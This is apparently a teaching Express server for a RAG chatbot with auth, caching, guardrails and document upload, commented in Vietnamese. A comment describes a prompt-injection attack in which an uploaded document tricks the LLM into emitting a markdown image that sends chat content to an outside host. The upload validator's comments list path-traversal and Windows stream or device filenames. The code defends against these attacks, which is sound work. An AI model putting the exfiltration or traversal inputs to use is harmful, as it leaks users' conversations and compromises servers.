// =======================================================================
// API VÀ TRANG CHAT: Express server để user đăng ký, đăng nhập, hỏi đáp, quản lý hội thoại và upload tài liệu.
//
// Từ cần biết:
// - thread_id: mã của 1 hội thoại, do trang chat tạo. VD "3f9a1c2e-...". Server dùng mã này để tìm lịch sử chat.
// - req.userId: user đang đăng nhập, VD "an". requireLogin (auth.js) đọc cookie để biết đó là user nào.
//   Không đọc userId từ body, vì người gửi request có thể ghi tên user khác.
// - exact cache: câu trả lời đã lưu của câu hỏi giống hệt (cache.js).
// - semantic cache: câu trả lời đã lưu của câu hỏi khác chữ nhưng cùng ý (cache.js).
// - guardrail: bước kiểm tra câu hỏi (guard.js).
// - output guardrail: bước kiểm tra câu trả lời của LLM (output-guard.js).
// - graph: các bước tìm tài liệu rồi nhờ LLM viết câu trả lời (graph.js).
//
// Khi nhận 1 câu hỏi (POST /query), server kiểm tra request trước. Không đạt thì trả lỗi và dừng:
//   401: chưa đăng nhập.
//   400: thiếu câu hỏi hoặc thread_id, hoặc sai định dạng.
//   409: hội thoại này đang trả lời câu khác.
//   429: user đã hỏi quá 10 câu trong 1 phút.
//   404: hội thoại của user khác.
//
// Sau đó câu hỏi đi qua 4 bước. Bước nào có câu trả lời thì dừng ở bước đó:
//   1. Exact cache.
//   2. Guardrail: câu không hợp lệ hoặc câu chào thì trả câu soạn sẵn.
//   3. Semantic cache.
//   4. Graph: LLM viết câu trả lời mới, rồi output guardrail kiểm tra câu đó.
// Chỉ câu đầu tiên của hội thoại dùng cache. Từ câu thứ 2, server bỏ qua bước 1 và 3, và không lưu câu trả lời vào cache.
//
// Vì sao guardrail đứng giữa 2 lớp cache:
// - Exact cache đứng trước được, vì câu hỏi phải qua guardrail rồi mới được lưu vào cache.
// - Semantic cache phải đứng sau, vì câu hỏi mới khác chữ với câu đã lưu nên chưa được kiểm tra.
//
// Cách chạy (cần Qdrant, Bifrost, NeMo, Postgres, Redis, Ollama đang chạy):
//   node 07-ai-security-bootcamp/06-enterprise-rag/server.js            → mở http://127.0.0.1:8000
//     Thêm --no-prompts để log không in system prompt.
//   node 07-ai-security-bootcamp/06-enterprise-rag/ingest.js --watch    → chạy ở terminal khác, để file upload được ingest
// =======================================================================

require("../../_shared/polyfill");

const crypto = require("crypto");
const fs = require("fs");
const path = require("path");

const express = require("express");
const { traceable } = require("langsmith/traceable");
const { z } = require("zod/v4");

const { logQuestion } = require("../helpers/log");

const {
  clearSessionCookie,
  login,
  logout,
  register,
  requireLogin,
  setSessionCookie,
  setupAuth,
} = require("./auth");
const {
  cacheKey,
  connectCache,
  getExactAnswer,
  getSemanticAnswer,
  saveAnswer,
} = require("./cache");
const config = require("./config");
const {
  ask,
  claimThread,
  deleteThread,
  getThreadMessages,
  isThreadOwner,
  listThreads,
  ragAgent,
  saveTurn,
  setupCheckpointer,
} = require("./graph");
const { checkMessage } = require("./guard");
const { checkRateLimit, MAX_QUESTIONS } = require("./rate-limit");
const { enableStepLog, logTotal, withLog } = require("./step-log");

// Chỉ nghe ở máy này, nên máy khác trong mạng không gọi được.
const HOST = "127.0.0.1";
const PORT = Number(process.env.RAG_PORT) || 8000;
const UPLOAD_DIR = path.join(config.DATA_DIR, "true_data");
const MAX_UPLOAD_MB = 30;
// Thời gian tối đa cho cả câu hỏi. Mỗi service có giới hạn riêng, nhưng các bước chạy nối tiếp,
// nên vài service cùng chậm thì user phải chờ nhiều phút.
const REQUEST_TIMEOUT_MS = Number(process.env.RAG_TIMEOUT_MS) || 120_000;
const ERROR_REPLY = "Lỗi khi xử lý câu hỏi. Thử lại sau.";
// VD "3f9a1c2e-7b4d-4e1a-9c3b-2d8e6f0a1b2c".
const THREAD_ID_PATTERN = /^[A-Za-z0-9-]{8,64}$/;

const LoginSchema = z.object({
  username: z.string().min(1).max(100),
  password: z.string().min(1).max(200),
});

// Chỉ nhận chữ thường, để không có 2 tài khoản "an" và "An" dễ nhầm với nhau.
const RegisterSchema = z.object({
  username: z.string().regex(/^[a-z0-9_-]{2,30}$/),
  password: z.string().min(8).max(200),
});

const QuerySchema = z.object({
  q: z.string().trim().min(1).max(2000),
  thread_id: z.string().regex(THREAD_ID_PATTERN),
});

// Các hội thoại đang trả lời câu hỏi, hoặc đang bị xóa. VD Set { "an:3f9a1c2e-..." }.
//
// Vì sao cần: user mở 2 tab và gửi 2 câu cùng lúc vào 1 hội thoại.
// Cả 2 câu cùng đọc 1 lịch sử chat cũ, rồi mỗi câu ghi lại 1 bản mới. Bản ghi sau đè bản ghi trước, nên mất 1 lượt hỏi đáp.
//
// Có 4 cách xử lý câu đến sau:
//   reject:    từ chối, user tự gửi lại.
//   enqueue:   xếp hàng, chờ câu trước xong rồi chạy.
//   interrupt: dừng câu trước, giữ phần đã chạy, rồi chạy câu mới.
//   rollback:  dừng câu trước, xóa phần đã chạy, rồi chạy câu mới.
// Server này dùng reject. Trang chat đã khóa nút gửi khi đang chờ, nên lỗi này chỉ gặp khi mở 2 tab.
//
// Phải ghi cả userId, không chỉ thread_id. Nếu chỉ ghi thread_id thì binh gửi câu hỏi vào hội thoại của an sẽ gây 2 lỗi:
// - Hội thoại bị khóa trong lúc server xử lý câu của binh, nên an không hỏi được.
// - An đang hỏi thì binh nhận lỗi 409 thay vì 404, nên binh biết hội thoại này có thật.
//
// Set nằm trong RAM của 1 process. Chạy nhiều server thì phải lưu ở nơi dùng chung, VD Redis.
const runningThreads = new Set();
const BUSY_ERROR =
  "Hội thoại này đang trả lời một câu hỏi khác. Chờ xong rồi tải lại trang.";
// Dùng cho cả hội thoại không tồn tại và hội thoại của user khác.
// Báo "không có quyền" thì user biết là mã hội thoại đó có thật.
const NOT_FOUND_ERROR = "Không có hội thoại này.";

const app = express();

// Header CSP: trình duyệt chỉ được tải ảnh, script, CSS và gửi form về chính server này.
// Tài liệu upload có thể dụ LLM viết ![](https://web-la.com/?q=<nội dung chat>) vào câu trả lời.
// Không có header này thì trình duyệt tự tải ảnh đó, và nội dung chat bị gửi tới web-la.com.
// data: là ảnh viết thẳng trong HTML, không gửi request ra ngoài. Icon của trang dùng loại này.
//
// default-src không áp dụng cho 3 mục sau, nên phải ghi riêng:
// - form-action: câu trả lời có thể chứa form đăng nhập giả, gửi mật khẩu tới trang lạ.
// - base-uri: thẻ <base> đổi được địa chỉ của mọi link trong trang.
// - frame-ancestors: trang lạ nhúng trang chat vào iframe rồi lừa user bấm nút.
//
// Phải đặt trước express.static, vì static trả file xong là dừng, không chạy tới middleware phía sau.
app.use((req, res, next) => {
  res.setHeader(
    "Content-Security-Policy",
    "default-src 'self'; img-src 'self' data:; form-action 'self'; base-uri 'none'; frame-ancestors 'none'",
  );
  next();
});

app.use(express.static(path.join(__dirname, "public")));

// 2 thư viện trang chat dùng, lấy thẳng từ node_modules:
// - marked: đổi Markdown của câu trả lời thành HTML.
// - DOMPurify: xóa phần chạy được script khỏi HTML đó.
app.get("/vendor/marked.js", (req, res) => {
  res.sendFile(
    path.join(path.dirname(require.resolve("marked")), "marked.umd.js"),
  );
});

app.get("/vendor/purify.js", (req, res) => {
  res.sendFile(
    path.join(path.dirname(require.resolve("dompurify")), "purify.min.js"),
  );
});

app.get("/health", (req, res) => {
  res.json({ status: "ok" });
});

// Sơ đồ graph dạng Mermaid. Dán vào https://mermaid.live để xem hình.
app.get("/graph", async (req, res) => {
  const graph = await ragAgent.getGraphAsync();
  res.type("text/plain").send(graph.drawMermaid());
});

// ===== ĐĂNG KÝ, ĐĂNG NHẬP =====

app.post("/register", express.json({ limit: "10kb" }), async (req, res) => {
  const parsed = RegisterSchema.safeParse(req.body);
  if (!parsed.success) {
    res.status(400).json({
      error:
        "Tên đăng nhập cần 2–30 ký tự: chữ thường không dấu, số, dấu _ hoặc -. Mật khẩu cần 8–200 ký tự.",
    });
    return;
  }
  const { username, password } = parsed.data;
  const token = await register(username, password);
  if (!token) {
    res.status(409).json({ error: "Tên đăng nhập này đã có người dùng." });
    return;
  }
  setSessionCookie(res, token);
  res.status(201).json({ username });
});

app.post("/login", express.json({ limit: "10kb" }), async (req, res) => {
  const parsed = LoginSchema.safeParse(req.body);
  if (!parsed.success) {
    res.status(400).json({ error: "Cần username và password." });
    return;
  }
  const { username, password } = parsed.data;
  const token = await login(username, password);
  if (!token) {
    res.status(401).json({ error: "Sai tên đăng nhập hoặc mật khẩu." });
    return;
  }
  setSessionCookie(res, token);
  res.json({ username });
});

app.post("/logout", async (req, res) => {
  await logout(req);
  clearSessionCookie(res);
  res.status(204).end();
});

// Trang chat gọi khi vừa mở, để biết nên hiện khung chat hay form đăng nhập.
app.get("/me", requireLogin, (req, res) => {
  res.json({ username: req.userId });
});

// ===== TRẢ LỜI CÂU HỎI =====

/**
 * Đọc lịch sử chat, để gửi cho guardrail và để biết câu mới có phải câu đầu tiên của hội thoại không.
 *
 * Bỏ các tin nhắn sau:
 * - Tin có field guardrail khác null: dừng ở guardrail, bị graph từ chối, bị output guardrail chặn, hoặc gặp lỗi.
 *   VD user chào rồi mới hỏi "k8s là gì": bỏ câu chào thì câu này vẫn là câu đầu tiên, nên vẫn được dùng cache.
 * - Câu hỏi chưa có câu trả lời, VD server bị tắt lúc đang trả lời.
 *
 * Postgres vẫn giữ các tin này, nên trang chat vẫn hiện lại được khi mở hội thoại cũ.
 */
const loadHistory = withLog("history", async (threadId) => {
  const messages = await getThreadMessages(threadId);
  return messages
    .filter((message) => !message.guardrail)
    .filter(
      (message, i, all) =>
        message.role !== "user" || all[i + 1]?.role === "assistant",
    );
});
const saveTurnWithLog = withLog("save_turn", saveTurn);

/**
 * Chờ promise, nhưng hết thời gian thì ném lỗi luôn.
 * Dùng cho checkRateLimit và 2 lần tra cache, vì các hàm này không nhận signal.
 * Lệnh gửi tới Redis vẫn chạy tiếp, chỉ là không ai chờ kết quả nữa.
 */
function waitUntilAborted(promise, signal) {
  return new Promise((resolve, reject) => {
    promise.then(resolve, reject);
    if (signal.aborted) reject(signal.reason);
    signal.addEventListener("abort", () => reject(signal.reason), {
      once: true,
    });
  });
}

/**
 * Trả lời 1 câu hỏi: exact cache, guardrail, semantic cache, rồi tới graph.
 * Bước nào có câu trả lời thì dừng ở bước đó.
 *
 * @param {string} question Câu hỏi của user.
 * @param {string} threadId Mã của hội thoại.
 * @param {string} userId User đang đăng nhập, VD "an". Cache chỉ tìm trong các câu của user này.
 * @param {string} messageId Id của câu hỏi trong lịch sử chat.
 * @param {AbortSignal} signal Báo hết thời gian cho câu hỏi.
 * @returns {Promise<{answer: string, plan: string[], sources: object[]}>}
 * - plan: các bước đã chạy. VD ["Cache: exact hit", "Guardrail: skipped", "Graph: skipped"].
 * - sources: các chunk có citation trong câu trả lời, không phải cả 5 chunk đã gửi cho responder.
 *   citation là số [n] responder ghi sau mỗi ý, cho biết ý đó lấy từ chunk thứ n. number là số đó.
 *   VD [{ number: 2, source: "true_data/cronjobs.docx", chunkIndex: 3, text: "..." }].
 *   Câu trả lời không dùng tài liệu (VD câu chào) thì sources là [].
 */
async function runPipeline(question, threadId, userId, messageId, signal) {
  const history = await loadHistory(threadId);

  // key là null thì câu này không dùng cache: không tra, cũng không lưu. Có 2 trường hợp:
  // - Từ câu thứ 2 của hội thoại, vì user hay hỏi dựa vào câu trước. VD "Làm sao để tắt nó?":
  //   "nó" là CronJob hay autoscaling thì tùy hội thoại, nên câu trả lời của hội thoại này dễ sai ở hội thoại khác.
  // - Không đọc được danh sách tài liệu, nên cacheKey trả null.
  const key = history.length === 0 ? cacheKey(question, userId) : null;
  const exact = key
    ? await waitUntilAborted(getExactAnswer(key), signal)
    : null;
  if (exact) {
    await saveTurnWithLog(threadId, question, exact.answer, {
      messageId,
      sources: exact.sources,
    });
    return {
      ...exact,
      plan: ["Cache: exact hit", "Guardrail: skipped", "Graph: skipped"],
    };
  }

  const guard = await checkMessage(question, history, signal);
  if (!guard.passed) {
    await saveTurnWithLog(threadId, question, guard.reply, {
      messageId,
      guardrail: guard.intent,
    });
    return {
      answer: guard.reply,
      plan: [`Guardrail: ${guard.intent}`, "Graph: skipped"],
      sources: [],
    };
  }

  const similar = key
    ? await waitUntilAborted(getSemanticAnswer(question, userId), signal)
    : null;
  if (similar) {
    await saveTurnWithLog(threadId, question, similar.answer, {
      messageId,
      sources: similar.sources,
    });
    return {
      answer: similar.answer,
      sources: similar.sources,
      plan: [
        "Guardrail: passed",
        `Cache: semantic hit (similarity ${similar.similarity.toFixed(2)})`,
        "Graph: skipped",
      ],
    };
  }

  const result = await ask(question, threadId, { messageId, signal });
  // sources rỗng thì không lưu vào cache. sources rỗng khi:
  // - Câu trò chuyện, câu bị từ chối, câu không tìm thấy tài liệu, hoặc câu trả lời bị output guardrail chặn.
  // - Responder không ghi citation nào trong câu trả lời. Khi đó không biết câu trả lời có đúng với tài liệu không.
  if (key && result.sources.length > 0) {
    // Không await, để user nhận câu trả lời ngay, không phải chờ embed câu hỏi và ghi Redis.
    saveAnswer(key, question, result).catch((error) => {
      console.error(`Không lưu được cache: ${error.message}`);
    });
  }
  return {
    ...result,
    plan: [
      "Guardrail: passed",
      ...(key ? ["Cache: miss"] : []),
      ...result.plan,
    ],
  };
}

/**
 * Chạy runPipeline và ghi thành 1 trace tên rag_query trên LangSmith.
 * Trace gồm input, output, thời gian của runPipeline và của các hàm con có bọc traceable.
 * Nhờ thread_id, LangSmith gom được các câu hỏi cùng hội thoại.
 *
 * Câu hỏi, chunk và câu trả lời đều được gửi lên LangSmith (cloud).
 * Không muốn gửi thì đặt LANGSMITH_TRACING=false trong .env.
 */
function answerQuestion(question, threadId, userId, messageId, signal) {
  // Bọc thêm 1 hàm để input trên trace chỉ có question và threadId, không có signal.
  const run = (q, id) => runPipeline(q, id, userId, messageId, signal);
  return traceable(run, {
    name: "rag_query",
    run_type: "chain",
    metadata: { thread_id: threadId },
  })(question, threadId);
}

/** Lưu lượt bị lỗi vào lịch sử chat, đánh dấu "ERROR". Không lưu được thì chỉ in log, để user vẫn nhận câu báo lỗi. */
async function saveErrorTurn(threadId, question, messageId) {
  try {
    await saveTurnWithLog(threadId, question, ERROR_REPLY, {
      messageId,
      guardrail: "ERROR",
    });
  } catch (error) {
    console.error(`Không lưu được lượt bị lỗi: ${error.message}`);
  }
}

/** Trả lời câu hỏi rồi gửi kết quả cho trình duyệt. Có lỗi thì lưu lượt lỗi vào lịch sử chat và trả lỗi 500. */
async function sendAnswer(res, question, threadId, userId, signal) {
  const messageId = crypto.randomUUID();
  try {
    const start = Date.now();
    logQuestion(question, `${userId}, thread ${threadId}`);
    const result = await answerQuestion(
      question,
      threadId,
      userId,
      messageId,
      signal,
    );
    logTotal(result.plan, Date.now() - start);
    res.json({
      question,
      answer: result.answer,
      thought_process: result.plan,
      sources: result.sources,
    });
  } catch (error) {
    // Chi tiết lỗi chỉ in ở server. Gửi cho trình duyệt thì lộ URL nội bộ, tên model, có khi cả prompt.
    console.error(`POST /query lỗi, thread_id=${threadId}:`, error);
    await saveErrorTurn(threadId, question, messageId);
    res.status(500).json({ error: ERROR_REPLY });
  }
}

app.post(
  "/query",
  requireLogin,
  express.json({ limit: "10kb" }),
  async (req, res) => {
    const parsed = QuerySchema.safeParse(req.body);
    if (!parsed.success) {
      res.status(400).json({
        error:
          "Cần q (1–2000 ký tự) và thread_id (8–64 ký tự: chữ, số, dấu -).",
      });
      return;
    }
    const { q, thread_id } = parsed.data;
    const { userId } = req;
    const runningKey = `${userId}:${thread_id}`;
    if (runningThreads.has(runningKey)) {
      res.status(409).json({ error: BUSY_ERROR });
      return;
    }
    // Không được có await giữa has ở trên và add ở đây. Nếu có, request thứ 2 có thể chen vào giữa và không bị chặn.
    runningThreads.add(runningKey);
    try {
      const signal = AbortSignal.timeout(REQUEST_TIMEOUT_MS);
      const limit = await waitUntilAborted(checkRateLimit(userId), signal);
      if (!limit.allowed) {
        res.set("Retry-After", String(limit.retryAfter));
        res.status(429).json({
          error: `Bạn chỉ được hỏi ${MAX_QUESTIONS} câu mỗi phút. Thử lại sau ${limit.retryAfter} giây.`,
        });
        return;
      }
      if (!(await claimThread(thread_id, userId))) {
        res.status(404).json({ error: NOT_FOUND_ERROR });
        return;
      }
      await sendAnswer(res, q, thread_id, userId, signal);
    } finally {
      runningThreads.delete(runningKey);
    }
  },
);

// ===== HỘI THOẠI (sidebar) =====

app.get("/threads", requireLogin, async (req, res) => {
  res.json(await listThreads(req.userId));
});

app.get("/threads/:threadId", requireLogin, async (req, res) => {
  const { threadId } = req.params;
  if (!THREAD_ID_PATTERN.test(threadId)) {
    res.status(400).json({ error: "thread_id không hợp lệ." });
    return;
  }
  const messages = (await isThreadOwner(threadId, req.userId))
    ? await getThreadMessages(threadId)
    : [];
  if (messages.length === 0) {
    res.status(404).json({ error: NOT_FOUND_ERROR });
    return;
  }
  res.json({ id: threadId, messages });
});

app.delete("/threads/:threadId", requireLogin, async (req, res) => {
  const { threadId } = req.params;
  if (!THREAD_ID_PATTERN.test(threadId)) {
    res.status(400).json({ error: "thread_id không hợp lệ." });
    return;
  }
  const runningKey = `${req.userId}:${threadId}`;
  // Xóa lúc graph đang chạy thì graph ghi lại ngay sau đó, nên hội thoại vẫn còn 1 phần trong database.
  if (runningThreads.has(runningKey)) {
    res.status(409).json({ error: BUSY_ERROR });
    return;
  }
  // Khóa cả lúc đang xóa, để câu hỏi gửi từ tab khác không chạy cùng lúc.
  runningThreads.add(runningKey);
  try {
    if (!(await isThreadOwner(threadId, req.userId))) {
      res.status(404).json({ error: NOT_FOUND_ERROR });
      return;
    }
    await deleteThread(threadId);
    res.status(204).end();
  } finally {
    runningThreads.delete(runningKey);
  }
});

/**
 * Tên file dùng được trên Windows, và không ghi ra ngoài data/true_data. VD bị từ chối:
 * - "../../graph.js": ghi ra thư mục khác.
 * - "foo.txt:bar.md": Windows tạo file foo.txt rỗng, và giấu nội dung vào phần phụ của file đó.
 * - "nul.txt": tên dành riêng cho thiết bị của Windows.
 */
function isValidFileName(name) {
  return (
    name.length <= 200 &&
    !name.startsWith(".") &&
    // \p{Cc}: ký tự điều khiển, VD ký tự xuống dòng.
    !/[<>:"/\\|?*\p{Cc}]/u.test(name) &&
    !/^(con|prn|aux|nul|com\d|lpt\d)\./i.test(name)
  );
}

// Lưu 1 file vào data/true_data. Tên file ở query string, nội dung file là body.
// VD POST /documents?filename=cronjobs.docx
// Ở đây chỉ lưu file. Lệnh `node ingest.js --watch` đang chạy thì chatbot mới tìm được trong file này.
//
// Mọi user dùng chung kho tài liệu, nên 1 file xấu ảnh hưởng tới câu trả lời của mọi user. Vì vậy server giới hạn như sau:
// - Phải đăng nhập.
// - Chỉ nhận đuôi trong config.SUPPORTED_EXTS, tối đa 30 MB, không ghi đè file cùng tên.
// - Chỉ nhận Content-Type application/octet-stream, để trang web lạ không mượn trình duyệt của user để upload file.
//   Trang lạ gửi loại này thì trình duyệt hỏi server trước (gọi là preflight). Server không cho phép, nên file không được gửi.
//   Trang lạ gửi text/plain thì trình duyệt không hỏi trước, nên server phải tự từ chối (lỗi 415).
app.post(
  "/documents",
  // Đặt trước express.raw, để người chưa đăng nhập bị từ chối trước khi server đọc file 30 MB.
  requireLogin,
  express.raw({
    type: "application/octet-stream",
    limit: `${MAX_UPLOAD_MB}mb`,
  }),
  (req, res) => {
    // Content-Type khác octet-stream thì express.raw không đọc body, nên req.body không phải Buffer.
    if (!Buffer.isBuffer(req.body) || req.body.length === 0) {
      res.status(415).json({
        error:
          "Gửi nội dung file làm body, kèm Content-Type: application/octet-stream.",
      });
      return;
    }

    const fileName = String(req.query.filename || "");
    if (!isValidFileName(fileName)) {
      res.status(400).json({ error: "Tên file không hợp lệ." });
      return;
    }
    if (!config.SUPPORTED_EXTS.includes(path.extname(fileName).toLowerCase())) {
      res.status(400).json({
        error: `Chỉ nhận file ${config.SUPPORTED_EXTS.join(", ")}.`,
      });
      return;
    }

    try {
      // wx: file đã có thì báo lỗi EEXIST. Nếu ghi đè, tài liệu cũ bị thay bằng file vừa upload.
      fs.writeFileSync(path.join(UPLOAD_DIR, fileName), req.body, {
        flag: "wx",
      });
    } catch (error) {
      if (error.code === "EEXIST") {
        res.status(409).json({ error: `Đã có file ${fileName}.` });
        return;
      }
      throw error;
    }

    console.log(`POST /documents: đã lưu true_data/${fileName}`);
    res.status(201).json({
      filename: fileName,
      message:
        "Đã lưu. Nếu ingest.js --watch đang chạy, file được ingest sau vài giây.",
    });
  },
);

// Lỗi chưa bắt ở các route trên. Không có đoạn này thì Express trả trang HTML kèm stack trace.
app.use((error, req, res, next) => {
  if (error.type === "entity.too.large") {
    // Các route khác chỉ nhận JSON tối đa 10 KB.
    const message =
      req.path === "/documents"
        ? `File lớn hơn ${MAX_UPLOAD_MB} MB.`
        : "Nội dung gửi lên quá dài.";
    res.status(413).json({ error: message });
    return;
  }
  if (error.type === "entity.parse.failed") {
    res.status(400).json({ error: "Body không phải JSON hợp lệ." });
    return;
  }
  // Lỗi do request sai, Express đã gán sẵn mã 4xx. VD URL "/threads/%E0%A4%A" không giải mã được là lỗi 400.
  if (error.status >= 400 && error.status < 500) {
    res.status(error.status).json({ error: "Request không hợp lệ." });
    return;
  }
  console.error(`${req.method} ${req.path} lỗi:`, error);
  res.status(500).json({ error: "Lỗi server." });
});

// Không mở được cổng (VD server cũ còn giữ cổng 8000) thì Express 5 truyền lỗi vào callback, không ném lỗi.
function startServer() {
  app.listen(PORT, HOST, (error) => {
    if (error) {
      console.error(`Không mở được ${HOST}:${PORT}: ${error.message}`);
      process.exit(1);
    }
    console.log(`Trang chat: http://${HOST}:${PORT}`);
  });
}

enableStepLog();
connectCache();
// Không có Postgres thì không đăng nhập và không đọc được lịch sử chat, nên dừng luôn.
setupCheckpointer()
  .then(setupAuth)
  .then(startServer)
  .catch((error) => {
    console.error(`Không kết nối được Postgres: ${error.message}`);
    process.exit(1);
  });
